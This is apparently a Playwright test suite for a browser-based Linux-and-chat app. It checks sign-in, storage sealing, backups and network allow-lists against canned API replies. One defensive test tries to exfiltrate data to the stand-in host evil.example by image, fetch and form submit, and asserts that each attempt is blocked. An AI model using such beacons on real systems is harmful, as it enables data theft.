// PLAYWRIGHT=<playwright-core> CHROME=<chromium> node test_page.mjs [url] : the page in a real browser. Model replies are canned.
import assert from 'node:assert/strict'; import http from 'node:http'; import fs from 'node:fs'; import path from 'node:path'; import { createRequire } from 'node:module'; import { execFileSync } from 'node:child_process';
const { chromium } = createRequire(import.meta.url)(process.env.PLAYWRIGHT || 'playwright');
const root = path.resolve('site'), shots = process.env.SHOTS;
const types = { '.html': 'text/html', '.js': 'text/javascript', '.css': 'text/css', '.json': 'application/json', '.wasm': 'application/wasm' };
const srv = http.createServer((q, a) => {
  const p = new URL(q.url, 'http://x').pathname;
  if (p === '/host.html') { a.writeHead(200, { 'content-type': 'text/html' }); return a.end('<body style="margin:0"><div id="b" style="height:100vh"></div>'); }
  const f = path.join(root, p.endsWith('/') ? p + 'index.html' : p);
  if (!f.startsWith(root) || !fs.existsSync(f)) { a.writeHead(404); return a.end(); }
  a.writeHead(200, { 'content-type': types[path.extname(f)] || 'application/octet-stream', 'content-length': fs.statSync(f).size, 'access-control-allow-origin': '*' }); fs.createReadStream(f).pipe(a);
});
await new Promise(r => srv.listen(0, r)); const PORT = srv.address().port, URL_ = process.argv[2] || `http://127.0.0.1:${PORT}/`, ALONE = URL_.startsWith('file:');
const cors = { 'access-control-allow-origin': '*', 'access-control-allow-headers': '*, authorization', 'access-control-allow-methods': '*' };
const J = (r, o) => r.fulfill({ status: 200, headers: cors, contentType: 'application/json', body: JSON.stringify(o) });
async function world(ctx) {
  await ctx.route(/rapp-auth\..*\/device$/, r => J(r, { device_code: 'd', user_code: 'ABCD-1234', verification_uri: 'https://github.com/login/device', interval: 1, expires_in: 900 }));
  await ctx.route(/rapp-auth\..*\/poll$/, r => J(r, { access_token: 'ghu_REALtoken' }));
  await ctx.route(/api\.github\.com/, r => J(r, r.request().url().includes('/v2/token') ? { token: 'tid=REALsession', expires_at: Date.now() / 1000 + 1500, endpoints: { api: 'https://api.individual.githubcopilot.com' } } : { login: 'tester' }));
  await ctx.route(/githubcopilot\.com/, r => {
    if (r.request().method() === 'OPTIONS') return r.fulfill({ status: 200, headers: cors });
    if (r.request().url().endsWith('/models')) return J(r, { data: [{ id: 'gpt-4o', name: 'GPT-4o', capabilities: { type: 'chat', supports: { tool_calls: true } }, model_picker_enabled: true }] });
    const b = JSON.parse(r.request().postData()), last = b.messages.at(-1), used = last.role === 'tool';
    const call = { id: 'c1', type: 'function', function: { name: 'ManageMemory', arguments: '{"memory_type":"fact","content":"The lantern is in the attic","importance":3}' } };
    const say = used ? 'Remembered. The lantern is in the attic.' : null, plain = !/remember/i.test(String(last.content));
    const text = say || (plain ? 'Hello from inside Linux.' : null);
    if (!b.stream) return J(r, { choices: [{ index: 0, message: text ? { role: 'assistant', content: text } : { role: 'assistant', content: null, tool_calls: [call] }, finish_reason: text ? 'stop' : 'tool_calls' }] });
    const ev = o => 'data: ' + JSON.stringify(o) + '\n\n';
    r.fulfill({ status: 200, headers: cors, contentType: 'text/event-stream', body: ev({ choices: [{ index: 0, delta: text ? { content: text } : { tool_calls: [{ index: 0, ...call }] } }] }) + ev({ choices: [{ index: 0, delta: {}, finish_reason: text ? 'stop' : 'tool_calls' }] }) + 'data: [DONE]\n\n' });
  });
}
const br = await chromium.launch({ executablePath: process.env.CHROME });
const ctx = await br.newContext({ viewport: { width: 1180, height: 760 } }); await world(ctx);
const watch = p => { p.bad = []; p.on('pageerror', e => p.bad.push(e.message)); p.on('console', c => c.type() === 'error' && p.bad.push(c.text())); return p; };
const shot = (p, n) => shots && p.screenshot({ path: `${shots}/${n}.png` });
const up = p => p.waitForFunction(() => document.documentElement.dataset.ready, null, { timeout: 90000 });
// ONLY='words' runs just the checks whose name holds them; those that share the first page need its first ones too
const only = process.env.ONLY; let ran = 0;
const test = async (n, fn) => { if (only && !n.includes(only)) return; ran++; const t = Date.now(); try { const r = await fn(); console.log(`ok   ${n} (${((Date.now() - t) / 1000).toFixed(1)}s) ${r || ''}`); } catch (e) { process.exitCode = 1; console.log(`FAIL ${n}\n${e.stack.split('\n').slice(0, 8).join('\n')}`); } };
const terminal = async p => { await p.click('#b-term'); await p.waitForFunction(() => document.activeElement?.className.includes('xterm')); await p.locator('#terminal').getByText('brainstem:~#').first().waitFor({ timeout: 60000 }); };      // open, and ready for typing
const say = async (f, text) => { const box = f.locator('textarea, input[type=text]').filter({ visible: true }).last(); await box.fill(text); await box.press('Enter'); };
const page = watch(await ctx.newPage()), chat = page.frameLocator('#chat');
const asked = []; page.on('request', q => /^(https?|wss?):/.test(q.url()) && asked.push(q.url()));
await test('opens', async () => { await page.goto(URL_); await up(page); await chat.locator('header').first().waitFor(); await page.waitForTimeout(1500); await shot(page, '1-open'); if (ALONE) assert.deepEqual(asked, [], 'a file on its own should ask the network for nothing'); });
await test('the chat page cannot see this browser’s storage for the site', async () => {
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame()); await page.evaluate(() => localStorage.setItem('vb_gh_token', 'fake'));
  assert.equal(await f.evaluate(() => { try { return parent.localStorage.getItem('vb_gh_token'); } catch (e) { return 'blocked'; } }), 'blocked'); assert.equal(await f.evaluate(() => localStorage.getItem('vb_gh_token')), null); });
await test('signs in from the page', async () => {
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame());
  await chat.getByRole('button', { name: 'Sign in with GitHub' }).click(); await chat.getByText('ABCD-1234').first().waitFor();
  for (let i = 0; ; i++) { const s = await f.evaluate(() => fetch('/health').then(r => r.json())); if (!/unauth/.test(s.status)) break; if (i > 20) throw new Error(JSON.stringify(s)); await page.waitForTimeout(500); } });
await test('chats in the real page and runs an agent', async () => { await say(chat, 'Please remember where the lantern is'); await chat.getByText('Remembered. The lantern is in the attic.').first().waitFor({ timeout: 30000 }); await page.waitForTimeout(600); await shot(page, '2-chat'); });
await test('a real terminal', async () => { await terminal(page); await page.keyboard.type('uname -srm; cat ~/.brainstem/COMMIT; echo "typed here" > ~/note.txt; echo DO""NE\n'); await page.locator('#terminal').getByText('DONE').waitFor({ timeout: 60000 }); await shot(page, '3-terminal'); assert.match(await page.locator('#terminal').innerText(), /Linux 7/); await page.click('#b-term'); });
await test('memory, files and sign-in survive a reload', async () => {
  await page.waitForTimeout(1500); await page.evaluate(() => brainstem.save()); const t = Date.now(); await page.reload(); await up(page); const ms = Date.now() - t;
  const f = page.frames().find(x => x.parentFrame() === page.mainFrame()); const s = await f.evaluate(() => fetch('/health').then(r => r.json())); assert.doesNotMatch(s.status, /unauth/);
  await terminal(page); await page.keyboard.type('cat ~/note.txt; cat ~/.brainstem/src/rapp_brainstem/.brainstem_data/*/*.json ~/.brainstem/src/rapp_brainstem/.brainstem_data/*.json 2>/dev/null | grep -o "The lantern is in the attic"; echo DO""NE\n'); await page.locator('#terminal').getByText('DONE').waitFor({ timeout: 60000 });
  const text = await page.locator('#terminal').innerText(); assert.match(text, /typed here\s*\n/); assert.match(text, /\n\s*The lantern is in the attic/); return `back in ${(ms / 1000).toFixed(1)}s`; });
await test('a second tab does not overwrite the first', async () => { const p = await ctx.newPage(); await p.goto(URL_); await up(p); assert.match(await p.textContent('#note'), /another tab/); await p.close(); });
if (!ALONE) await test('works inside another site, after being allowed', async () => {
  const p = watch(await ctx.newPage()); await p.goto(`http://localhost:${PORT}/host.html`);
  await p.evaluate(async u => { const { brainstem } = await import(u + 'embed.js'); window.b = await brainstem(document.getElementById('b')); }, URL_);
  const inner = p.frameLocator('#b iframe'); const chatIn = p.frames().find(f => f.url().startsWith(URL_)).childFrames()[0];
  await chatIn.evaluate(() => fetch('/login', { method: 'POST' })); await p.waitForTimeout(3500);
  const no = p.evaluate(() => b.ask('hi').catch(e => e.message)); await inner.getByRole('button', { name: 'Don’t allow' }).click(); assert.equal(await no, 'not allowed');
  const yes = p.evaluate(() => b.ask('hi')); await inner.getByRole('button', { name: 'Allow', exact: true }).click(); assert.equal(await yes, 'Hello from inside Linux.'); await shot(p, '4-embedded'); await p.close(); });
const frame = p => p.frames().find(x => x.parentFrame() === p.mainFrame());
const fresh = async (config, prep, more = '') => { const c = await br.newContext({ viewport: { width: 1180, height: 760 }, acceptDownloads: true }); await world(c); if (config) await c.route(/\/config\.json$/, r => J(r, config)); await prep?.(c); const p = watch(await c.newPage()); await p.goto(URL_ + more); return p; };
const signIn = async p => { await frame(p).evaluate(() => fetch('/login', { method: 'POST' })); for (let i = 0; i < 20; i++) { const s = await frame(p).evaluate(() => fetch('/login/poll', { method: 'POST' }).then(r => r.json())); if (s.status === 'ok') return; await p.waitForTimeout(600); } throw new Error('never signed in'); };
const signedIn = p => frame(p).evaluate(() => fetch('/chat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"user_input":"hi"}' }).then(r => r.json()).then(d => d.response || ''));
const kept = p => p.evaluate(async () => { const d = await new Promise(ok => { const r = indexedDB.open('brainstem-tab'); r.onsuccess = () => ok(r.result); }), t = d.transaction('kv').objectStore('kv'), get = q => new Promise(ok => { q.onsuccess = () => ok(q.result); });
  const keys = await get(t.getAllKeys()), vals = await get(d.transaction('kv').objectStore('kv').getAll()); let all = '';
  for (const v of vals) for (const x of [v, v?.bytes, v?.sealed]) if (x instanceof Uint8Array) { all += new TextDecoder('latin1').decode(x); if (x[0] === 0x1f && x[1] === 0x8b) all += await new Response(new Blob([x]).stream().pipeThrough(new DecompressionStream('gzip'))).text(); } else all += JSON.stringify(x, (k, y) => y instanceof Uint8Array ? 0 : y) || '';
  return { keys, all, session: Object.values(sessionStorage).join(), sealed: vals.filter(v => v.sealed).length }; });
const unlockWith = async (p, w) => { await p.locator('#secret input').first().fill(w); await p.locator('#secret button.main').click(); };

const addAgent = (p, name, body) => frame(p).evaluate(async ([n, src]) => { const f = new FormData(); f.append('file', new Blob([src]), n); return (await fetch('/agents/import', { method: 'POST', body: f })).status; }, [name.toLowerCase() + '_agent.py', `from agents.basic_agent import BasicAgent\nclass ${name}Agent(BasicAgent):\n    def __init__(self):\n        self.name="${name}"; self.metadata={"name":"${name}","description":"d","parameters":{"type":"object","properties":{}}}\n        super().__init__(self.name,self.metadata)\n    def perform(self, **k): return ${body || '"x"'}\n`]);
const listed = p => frame(p).evaluate(() => fetch('/agents').then(r => r.text()));
const older = (p, mins) => p.evaluate(async m => { const d = await new Promise(ok => { const r = indexedDB.open('brainstem-tab'); r.onsuccess = () => ok(r.result); }), t = d.transaction('kv', 'readwrite').objectStore('kv'), g = t.get('files'); await new Promise(ok => { g.onsuccess = () => { t.put({ ...g.result, at: g.result.at - m * 60000 }, 'files').onsuccess = ok; }; }); }, mins);
const lockIt = async (p, words) => { const [a, b] = await p.locator('#secret input').all(); await a.fill(words); await b.fill(words); await p.locator('#secret button.main').click(); await p.locator('#code button.main').waitFor({ timeout: 20000 }); const code = await p.locator('#code code').textContent(); await p.locator('#code button.main').click(); return code; };

await test('“Get help” shows the text first and never touches this computer', async () => {
  const mine = []; page.on('request', q => /:7071/.test(q.url()) && mine.push(q.url())); let opened = 0; ctx.on('page', () => opened++);
  await frame(page).evaluate(() => { fullTranscript.push({ role: 'user', content: 'my key is ghp_' + 'a'.repeat(36) }); shareWithAdmin(); });
  await page.locator('#help textarea').waitFor(); const t = await page.locator('#help textarea').inputValue(); assert.ok(t.length > 100); assert.doesNotMatch(t, /ghp_a/); assert.equal(opened, 0); await shot(page, '6-help');
  await page.fill('#help textarea', 'only this'); await ctx.route(/github\.com\/.*issues/, r => r.fulfill({ body: 'x' })); const [tab] = await Promise.all([ctx.waitForEvent('page'), page.click('#help button.main')]); await tab.waitForURL(/github/); assert.equal(new URL(tab.url()).searchParams.get('body'), 'only this'); await tab.close(); assert.deepEqual(mine, []); });
await test('the chat page cannot send anything to other sites', async () => {
  let out = 0; await ctx.route(/evil\.example/, r => { out++; r.fulfill({ body: 'x' }); });
  await frame(page).evaluate(async () => { document.body.append(Object.assign(new Image(), { src: 'https://evil.example/i?memory' })); await fetch('https://evil.example/f').catch(() => {}); const f = document.createElement('form'); f.action = 'https://evil.example/s'; document.body.append(f); f.submit(); await new Promise(r => setTimeout(r, 500)); }); assert.equal(out, 0); page.bad = page.bad.filter(b => !/evil\.example/.test(b)); });
await test('nothing stored holds a real token; closing the tab signs you out', async () => {
  await page.evaluate(() => brainstem.save()); const k = await kept(page); assert.ok(k.keys.includes('files') && !k.keys.includes('vault')); assert.match(k.all, /lantern is in the attic/); assert.doesNotMatch(k.all, /REAL/);
  await page.close(); const p = watch(await ctx.newPage()); await p.goto(URL_); await up(p); assert.match((await frame(p).evaluate(() => fetch('/health').then(r => r.json()))).status, /unauth/); await p.close(); });
await test('a new site is asked about, and the answer is kept', async () => {
  const p = await fresh(null, c => c.route(/new\.example/, r => r.fulfill({ headers: cors, body: 'fetched it' }))); await up(p); await terminal(p);
  const run = 'python3 -c "import urllib.request as u; print(u.urlopen(\'https://new.example/\').read())"\n'; await p.keyboard.type(run); await p.getByText('wants to contact new.example').waitFor({ timeout: 60000 }); await shot(p, '7-site'); await p.getByRole('button', { name: 'Block' }).click(); await p.waitForTimeout(1500); assert.match(await p.locator('#terminal').innerText(), /403/);
  await p.evaluate(() => 0); await p.waitForTimeout(60000); await p.click('#terminal'); await p.keyboard.type(run); await p.getByRole('button', { name: 'Always allow' }).click({ timeout: 20000 }); await p.waitForTimeout(1500); assert.match(await p.locator('#terminal').innerText(), /fetched it/); assert.match((await kept(p)).all, /new\.example/); await p.context().close(); });
let locked;
await test('a lock seals everything stored, and keeps you signed in', async () => {
  const p = await fresh(); await up(p); await signIn(p); assert.match(await signedIn(p), /Hello/); await frame(p).evaluate(() => fetch('/chat', { method: 'POST', headers: { 'content-type': 'application/json' }, body: '{"user_input":"Please remember it"}' })); await p.evaluate(() => brainstem.save());
  await p.click('#b-lock'); await unlockWith(p, 'short'); assert.match(await p.locator('#secret b').textContent(), /12/); await lockIt(p, 'correct horse battery'); await p.getByText('Locked with your passphrase').waitFor();
  const k = await kept(p); assert.doesNotMatch(k.all, /lantern|REAL|_tab_/); assert.equal(k.session, ''); assert.equal(k.sealed, k.keys.length - 1, String(k.keys)); 
  await p.click('#b-backups'); await p.click('#b-keep'); const [d] = await Promise.all([p.waitForEvent('download'), p.getByRole('button', { name: 'Save the file' }).click()]); locked = await d.path(); assert.doesNotMatch(fs.readFileSync(locked, 'latin1'), /lantern|REAL|_tab_/); locked = { name: 'my.brainstem', mimeType: 'application/octet-stream', buffer: fs.readFileSync(locked) };
  await p.click('#b-lock'); await p.locator('#secret input').first().waitFor(); await unlockWith(p, 'not the passphrase'); await p.getByText('That isn’t it').waitFor(); await unlockWith(p, 'correct horse battery'); await up(p); assert.match(await signedIn(p), /Hello/); assert.doesNotMatch((await kept(p)).all, /lantern|REAL|_tab_/);
  await p.click('#b-backups'); await p.click('#b-unlock'); await p.getByRole('button', { name: 'Take it off' }).click(); await p.getByText('The passphrase is off').waitFor(); const o = await kept(p); assert.ok(!o.keys.includes('lock') && !o.keys.includes('vault')); assert.doesNotMatch(o.all, /REAL/); assert.match(o.all, /lantern/); await p.context().close(); });
await test('a locked copy opens in another browser with its passphrase only', async () => {
  const p = await fresh(); await up(p); await p.setInputFiles('#file', locked); await unlockWith(p, 'wrong one entirely'); await p.getByText('That isn’t it').waitFor(); await unlockWith(p, 'correct horse battery'); await p.getByRole('button', { name: 'Replace' }).click(); await p.locator('#secret input').first().waitFor(); await p.waitForTimeout(500); await p.waitForFunction(() => document.getElementById('secret').open); await unlockWith(p, 'correct horse battery'); await up(p); assert.match(await signedIn(p), /Hello/); await p.context().close(); });
await test('someone who used the older version keeps everything, and their token leaves storage', async () => {
  const old = execFileSync('python3', ['-c', `import tarfile,io,json,sys
b=io.BytesIO();t=tarfile.open(fileobj=b,mode='w:gz')
for n,d in (('gone.json','[]'),('root/.brainstem/src/rapp_brainstem/.copilot_token',json.dumps({'access_token':'ghu_REALtoken','refresh_token':None,'saved_at':1})),('root/note.txt','my old note')):
  i=tarfile.TarInfo(n);i.size=len(d);t.addfile(i,io.BytesIO(d.encode()))
t.close();sys.stdout.write(b.getvalue().hex())`], { encoding: 'utf8' });
  const p = await fresh(); await up(p); await p.evaluate(async h => { const d = await new Promise(ok => { const r = indexedDB.open('brainstem-tab'); r.onsuccess = () => ok(r.result); }), t = d.transaction('kv', 'readwrite'); t.objectStore('kv').put({ bytes: Uint8Array.from(h.match(/../g), x => parseInt(x, 16)), at: 1 }, 'files'); await new Promise(ok => { t.oncomplete = ok; }); }, old);
  assert.match((await kept(p)).all, /REAL/); await p.reload(); await up(p); await p.waitForTimeout(1500); const k = await kept(p); assert.doesNotMatch(k.all, /REAL/); assert.match(k.all, /my old note/); assert.match(await signedIn(p), /Hello/); await p.context().close(); });
if (!ALONE) await test('company settings: a passphrase is required and only listed sites work', async () => {
  const p = await fresh({ relay: '', requirePassphrase: true, askAboutOtherSites: false, sites: ['ok.example'] }, c => c.route(/ok\.example/, r => r.fulfill({ headers: cors, body: 'listed' }))); await p.locator('#secret input').first().waitFor({ timeout: 60000 }); await p.keyboard.press('Escape'); await p.keyboard.press('Escape'); await p.waitForTimeout(300); assert.ok(await p.evaluate(() => document.getElementById('secret').open)); await lockIt(p, 'a company passphrase'); await up(p); assert.ok(await p.locator('#b-unlock').isHidden());
  await terminal(p); await p.keyboard.type('for s in ok no; do python3 -c "import requests; r=requests.get(\'https://$s.example/\'); print(r.status_code, r.text)"; done\n'); await p.locator('#terminal').getByText('403 no.example is not').waitFor({ timeout: 40000 }); const t = await p.locator('#terminal').innerText(); assert.match(t, /200 listed/); assert.match(t, /403 no\.example is not on your/); await p.context().close(); });
await test('the chat page never takes the cursor while you type somewhere else', async () => {
  const p = await fresh(); await up(p); await p.click('#b-lock'); const box = p.locator('#secret input').first(); await box.waitFor(); await box.pressSequentially('half a pass'); await frame(p).evaluate(() => document.getElementById('input').focus()); await p.keyboard.type('phrase'); assert.equal(await box.inputValue(), 'half a passphrase'); assert.equal(await frame(p).evaluate(() => document.getElementById('input').value), ''); await p.context().close(); });
await test('a first Python command, typed at once in a new browser, answers quickly', async () => {
  const p = await fresh(), q = []; p.on('request', r => /\/disk\//.test(r.url()) && q.push(r.url())); await up(p); await terminal(p); const t = Date.now(); await p.keyboard.type('python3 -c "import requests; print(6*7)"; echo DO""NE\n'); await p.locator('#terminal').getByText('DONE').waitFor({ timeout: 60000 }); const ms = Date.now() - t; await p.context().close(); assert.ok(ms < 8000, ms + ' ms'); return `${(ms / 1000).toFixed(1)}s, ${q.length} small files fetched`; });
if (!ALONE) await test('a damaged or swapped machine is not started', async () => {
  const p = await fresh(null, c => c.route(/state\.bin\.zst/, async r => { const b = Buffer.from(fs.readFileSync('site/state.bin.zst')); b[5000] ^= 1; await r.fulfill({ body: b }); })); await p.getByText('arrived damaged').waitFor({ timeout: 30000 }); await p.context().close(); });
await test('you can go back to an earlier version', async () => {
  const p = await fresh(); await up(p); await addAgent(p, 'Alpha'); await p.evaluate(() => brainstem.save()); await older(p, 30);
  await frame(p).evaluate(() => fetch('/agents/alpha_agent.py', { method: 'DELETE' })); await p.evaluate(() => brainstem.save()); assert.doesNotMatch(await listed(p), /alpha/);
  await p.click('#b-backups'); await shot(p, '9-backups'); await p.locator('#versions button').first().click(); await p.getByRole('button', { name: 'Go back to it' }).click(); await p.waitForTimeout(1500); await up(p); assert.match(await listed(p), /alpha/);
  await p.click('#b-backups'); await p.locator('#versions button').first().click(); await p.getByRole('button', { name: 'Go back to it' }).click(); await p.waitForTimeout(1500); await up(p); assert.doesNotMatch(await listed(p), /alpha/, 'going back can itself be undone'); await p.context().close(); });
if (!ALONE) await test('it backs itself up to a folder you choose, and the copy opens elsewhere', async () => {
  const p = await fresh(null, c => c.addInitScript(() => { window.showDirectoryPicker = () => navigator.storage.getDirectory(); })); await up(p); await addAgent(p, 'Beta');
  await p.click('#b-backups'); await p.click('#b-folder'); await p.getByText(/Last copy/).waitFor(); await p.locator('#backups .close').click();
  const inFolder = () => p.evaluate(async () => { const out = {}; for await (const [n, h] of (await navigator.storage.getDirectory()).entries()) out[n] = Array.from(new Uint8Array(await (await h.getFile()).arrayBuffer())); return out; });
  const one = await inFolder(), names = Object.keys(one).sort().reverse(); assert.equal(names.length, 2); assert.match(names[0], /^brainstem-latest-\w{4}\.brainstem$/); assert.match(names[1], /^brainstem-\d{4}-\d\d-\d\d-\w{4}\.brainstem$/);
  await p.click('#b-lock'); await lockIt(p, 'a folder passphrase'); await p.waitForTimeout(1500); const then = await inFolder(), two = Buffer.from(then[names[0]]); for (const n of names) assert.equal(Buffer.from(then[n]).subarray(0, 9).toString(), 'BRAINSTEM', 'after a lock is added, every copy in the folder is locked');
  const q = await fresh(); await up(q); await q.setInputFiles('#file', { name: names[0], mimeType: 'application/octet-stream', buffer: two }); await unlockWith(q, 'a folder passphrase'); await q.getByRole('button', { name: 'Replace' }).click(); await q.waitForFunction(() => document.getElementById('secret').open); await q.waitForTimeout(800); await unlockWith(q, 'a folder passphrase'); await up(q); assert.match(await listed(q), /beta/); await q.context().close();
  await p.context().addInitScript(() => { FileSystemHandle.prototype.queryPermission = async () => 'prompt'; }); await p.reload(); await p.locator('#secret input').first().waitFor(); await unlockWith(p, 'a folder passphrase'); await up(p); assert.match(await p.textContent('#b-backups'), /paused/i); await p.context().close(); });
await test('a recovery key opens a lock when the passphrase is forgotten', async () => {
  const p = await fresh(); await up(p); await addAgent(p, 'Gamma'); await p.evaluate(() => brainstem.save()); await p.click('#b-lock'); const code = await lockIt(p, 'soon to be forgotten'); assert.match(code, /^([0-9A-Z]{4}-){7}[0-9A-Z]{4}$/); await p.waitForTimeout(500);
  assert.ok(!(await kept(p)).all.includes(code.slice(0, 9)), 'the key is stored nowhere'); await p.reload(); await p.locator('#secret input').first().waitFor(); await unlockWith(p, code.toLowerCase().replaceAll('-', ' ')); await p.getByText('Choose a new passphrase').waitFor({ timeout: 20000 });
  const next = await lockIt(p, 'remembered this time'); assert.notEqual(next, code); await up(p); assert.match(await listed(p), /gamma/); await p.reload(); await p.locator('#secret input').first().waitFor(); await unlockWith(p, code); await p.getByText('That isn’t it').waitFor(); await unlockWith(p, 'remembered this time'); await up(p); await p.context().close(); });
await test('the activity list shows everything that left, and what was blocked', async () => {
  const p = await fresh(null, c => c.route(/raw\.githubusercontent\.com/, r => r.fulfill({ headers: cors, body: '{}' }))); await up(p); await signIn(p); await signedIn(p); await frame(p).evaluate(() => fetch('https://raw.githubusercontent.com/kody-w/RAR/main/registry.json').then(r => r.text()));
  assert.equal(await frame(p).evaluate(() => fetch('https://evil.example/x').then(() => 'out', () => 'stopped')), 'stopped');
  await p.click('#b-log'); const t = await p.locator('#activity table').innerText(); await shot(p, '10-activity'); for (const s of ['api.github.com', 'githubcopilot.com', 'raw.githubusercontent.com', 'Sign-in']) assert.ok(t.includes(s), s + '\n' + t); assert.match(t, /evil\.example.*Blocked/); assert.doesNotMatch(t, /REAL|_tab_/);
  await p.locator('#activity .close').click(); await p.evaluate(() => brainstem.save()); await p.reload(); await up(p); await p.click('#b-log'); assert.match(await p.locator('#activity table').innerText(), /githubcopilot/); await p.context().close(); });
await test('added agents are boxed until you trust them', async () => {
  const p = await fresh(); await up(p); await addAgent(p, 'Delta'); await p.click('#b-agents'); const row = p.locator('#agents li', { hasText: 'delta' }); assert.match(await row.innerText(), /boxed/i); await shot(p, '11-agents');
  await row.getByRole('button', { name: 'Trust' }).click(); await p.getByRole('button', { name: 'Trust it' }).click(); await row.getByText('Trusted').waitFor(); await p.locator('#agents .close').click(); await p.reload(); await up(p); await p.click('#b-agents'); await row.getByText('Trusted').waitFor();
  await row.getByRole('button', { name: 'Box it' }).click(); await row.getByText(/boxed/i).waitFor(); await p.context().close(); });
if (!ALONE) await test('a company link needs a passphrase, keeps help private and locks itself when left alone', async () => {
  const p = await fresh(null, null, '?company'); await p.locator('#secret input').first().waitFor({ timeout: 60000 }); await lockIt(p, 'a company passphrase'); await up(p); await frame(p).evaluate(() => shareWithAdmin()); await p.locator('#help textarea').waitFor(); assert.ok(await p.getByRole('button', { name: 'Open on GitHub' }).isHidden()); assert.ok(await p.getByRole('button', { name: 'Copy' }).isVisible()); assert.doesNotMatch(await p.locator('#help').innerText(), /public/i); await p.context().close();
  const q = await fresh({ relay: '', requirePassphrase: true, lockAfterMinutes: 0.05 }); await q.locator('#secret input').first().waitFor({ timeout: 60000 }); await lockIt(q, 'a company passphrase'); await up(q); await q.getByText('This Brainstem is locked').waitFor({ timeout: 20000 }); await q.context().close(); });
if (!ALONE) await test('the IT page checks a network and says what is blocked', async () => {
  const c = await br.newContext({ viewport: { width: 1000, height: 1100 } }); await world(c); await c.route(/enterprise\.githubcopilot\.com/, r => r.abort()); await c.route(/raw\.githubusercontent\.com/, r => r.fulfill({ headers: cors, body: '{}' })); const p = watch(await c.newPage()); await p.goto(new URL('it.html', URL_).href); await p.click('#check'); await p.getByText(/Finished/).waitFor({ timeout: 30000 }); await shot(p, '12-it');
  assert.match(await p.locator('li', { hasText: 'api.enterprise.githubcopilot.com' }).innerText(), /Blocked/); assert.match(await p.locator('li', { hasText: 'api.github.com' }).innerText(), /Works/); await c.close(); });
await test('fits a phone', async () => { const c = await br.newContext({ viewport: { width: 390, height: 780 }, isMobile: true, hasTouch: true, deviceScaleFactor: 2 }); await world(c); const p = await c.newPage(); await p.goto(URL_); await up(p); await p.waitForTimeout(1200); await shot(p, '5-phone'); assert.ok(await p.evaluate(() => document.documentElement.scrollWidth <= innerWidth)); await c.close(); });
console.log('page errors:', page.bad.length ? page.bad : 'none');
if (!ran) { console.log('no check is called that'); process.exitCode = 1; }
await br.close(); process.exit();
